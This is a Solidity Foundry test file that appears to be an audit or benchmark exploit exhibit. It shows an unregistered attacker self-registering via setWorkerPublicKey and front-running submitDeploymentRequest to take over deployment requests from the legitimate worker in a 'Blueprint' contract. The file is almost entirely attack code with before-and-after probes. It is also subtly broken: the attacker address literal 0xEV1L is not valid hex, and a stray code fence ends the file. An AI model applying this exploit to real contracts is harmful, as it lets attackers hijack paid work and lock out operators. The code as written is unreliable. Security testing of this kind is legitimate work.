// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L06_r1 is ExhibitHarness {
    function _newRequest(bytes32 projId) internal returns (bytes32 reqId) {
        vm.prank(address(0xBEEF)); // normal user
        reqId = blueprint.createProjectIDAndDeploymentRequest(projId, "proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // legitimate worker registers
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey("legit-pubkey");

        // --- probe before attack: worker claims a fresh request ---
        bytes32 proj1 = bytes32(uint256(1));
        bytes32 req1 = _newRequest(proj1);
        vm.startPrank(workerAddress);
        bool okBefore = _probe(
            "workerClaimDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (proj1, req1))
        );
        vm.stopPrank();
        assertTrue(okBefore, "worker could not claim before attack");

        // --- attack: unregistered attacker self-registers and front-runs the claim ---
        address attacker = address(0xEV1L);
        bytes32 proj2 = bytes32(uint256(2));
        bytes32 req2 = _newRequest(proj2);

        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey("evil-pubkey");
        blueprint.submitDeploymentRequest(proj2, req2);
        vm.stopPrank();

        // attacker is now assigned worker
        (, address assigned) = blueprint.requestDeploymentStatus(req2);
        assertEq(assigned, attacker, "attacker not assigned as worker");

        // --- probe after attack: same legitimate operation now fails ---
        vm.startPrank(workerAddress);
        bool okAfter = _probe(
            "workerClaimDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (proj2, req2))
        );
        vm.stopPrank();
        assertFalse(okAfter, "legitimate worker still able to claim");
    }
}
```